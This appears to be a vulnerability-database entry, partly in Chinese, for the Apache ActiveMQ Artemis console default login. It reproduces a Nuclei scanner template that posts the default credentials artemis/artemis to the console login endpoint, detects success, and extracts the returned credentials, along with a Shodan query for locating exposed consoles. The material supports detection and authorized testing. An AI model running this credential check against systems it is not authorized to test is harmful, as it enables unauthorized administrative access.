---
title: 'activemq-artemis-default-login: Apache ActiveMQ Artemis Console Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache ActiveMQ Artemis
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/activemq/activemq-artemis-default-login.yaml
biupoc_url: https://poc.biu.life/ti/GAF7bbYoxxppLMb86EFSi4Hw7ywJZ_lF5eJHgSXGaThXyEP29uE-yuo59flJqLYauLhi4BDQ-5F3jvhI86LCGELiFollVgtqedjEteiZKyjqwxKJ72687w
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/activemq/activemq-artemis-default-login.yaml
- https://artemis.apache.org/components/artemis/documentation/latest/management-console.html
- https://stackoverflow.com/questions/78518084/log-in-activemq-artemis-web-console-from-docker
- https://pentest-tools.com/vulnerabilities-exploits/apache-activemq-artemis-console-default-login_27314
- https://github.com/projectdiscovery/nuclei-templates/issues/15762
- https://www.acunetix.com/vulnerabilities/web/apache-activemq-default-administrative-credentials/
- https://nipunadilhara.medium.com/apache-activemq-artemis-101-4821582c6670
- https://www.redpill-linpro.com/techblog/2020/10/06/activemq-artemis-getting-started.html
- https://access.redhat.com/solutions/3716391
- https://artemis.apache.org/components/artemis/documentation/latest/security.html
---

# activemq-artemis-default-login: Apache ActiveMQ Artemis Console Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GAF7bbYoxxppLMb86EFSi4Hw7ywJZ_lF5eJHgSXGaThXyEP29uE-yuo59flJqLYauLhi4BDQ-5F3jvhI86LCGELiFollVgtqedjEteiZKyjqwxKJ72687w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache ActiveMQ Artemis
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detected Apache ActiveMQ Artemis console default login credentials were discovered.

## PoC

```yaml
id: activemq-artemis-default-login

info:
  name: Apache ActiveMQ Artemis Console Default Login
  author: pdteam
  severity: high
  description: |
   Detected Apache ActiveMQ Artemis console default login credentials were discovered.
  reference:
    - https://activemq.apache.org/components/artemis/documentation/latest/management-console.html
  metadata:
    max-request: 2
    vendor: apache
    product: activemq
    shodan-query: title:"ActiveMQ Artemis Console"
  tags: apache,activemq,artemis,default-login,vuln

http:
  - method: POST
    path:
      - '{{BaseURL}}/console/auth/login'
    headers:
      Content-Type: application/json
      X-Requested-With: XMLHttpRequest
    body: |-
      {"username":"{{username}}","password":"{{password}}"}

    stop-at-first-match: true
    payloads:
      username:
        - artemis
      password:
        - artemis
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'contains(content_type, "application/json")'

      - type: word
        part: body
        words:
          - '{"credentials"'
          - '"principals":['
          - 'org.apache.activemq'
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: credential
        part: body
        group: 0
        regex:
          - '{"credentials":.*}'
# digest: 4a0a0047304502202bcfb2355b7ea94bfb42f9a22a6ced3db19ebb131375dfd6339d8f3a51b5cb79022100cfa9d6955d6f51948e3d2488be44e0bf112ac9017cd056688f8a8aea10ba7b4a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_activemq-artemis-default-login-apache-activemq-artemis-console-default-login.yaml`](../../pocs/2025/2025_activemq-artemis-default-login-apache-activemq-artemis-console-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/activemq/activemq-artemis-default-login.yaml
- https://artemis.apache.org/components/artemis/documentation/latest/management-console.html
- https://stackoverflow.com/questions/78518084/log-in-activemq-artemis-web-console-from-docker
- https://pentest-tools.com/vulnerabilities-exploits/apache-activemq-artemis-console-default-login_27314
- https://github.com/projectdiscovery/nuclei-templates/issues/15762
- https://www.acunetix.com/vulnerabilities/web/apache-activemq-default-administrative-credentials/
- https://nipunadilhara.medium.com/apache-activemq-artemis-101-4821582c6670
- https://www.redpill-linpro.com/techblog/2020/10/06/activemq-artemis-getting-started.html
- https://access.redhat.com/solutions/3716391
- https://artemis.apache.org/components/artemis/documentation/latest/security.html
